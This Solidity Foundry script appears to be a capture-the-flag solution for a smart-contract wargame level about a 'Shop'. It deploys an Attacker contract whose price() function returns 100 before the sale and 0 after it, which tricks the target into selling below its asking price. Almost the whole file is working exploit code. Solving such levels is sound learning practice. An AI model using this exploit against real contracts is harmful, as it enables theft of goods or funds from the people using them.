// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function buy() external;
    function price() external view returns (uint256);
    function isSold() external view returns (bool);
}

interface IBuyer {
    function price() external view returns (uint256);
}

contract Attacker is IBuyer {
    ITarget public shop;

    constructor(address _shop) {
        shop = ITarget(_shop);
    }

    function price() external view override returns (uint256) {
        if (!shop.isSold()) {
            return 100;
        } else {
            return 0;
        }
    }

    function buy() external {
        shop.buy();
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget shop = ITarget(INSTANCE);

        Attacker attacker = new Attacker(address(shop));

        attacker.buy();

 

        tearDownBase();
    }
}
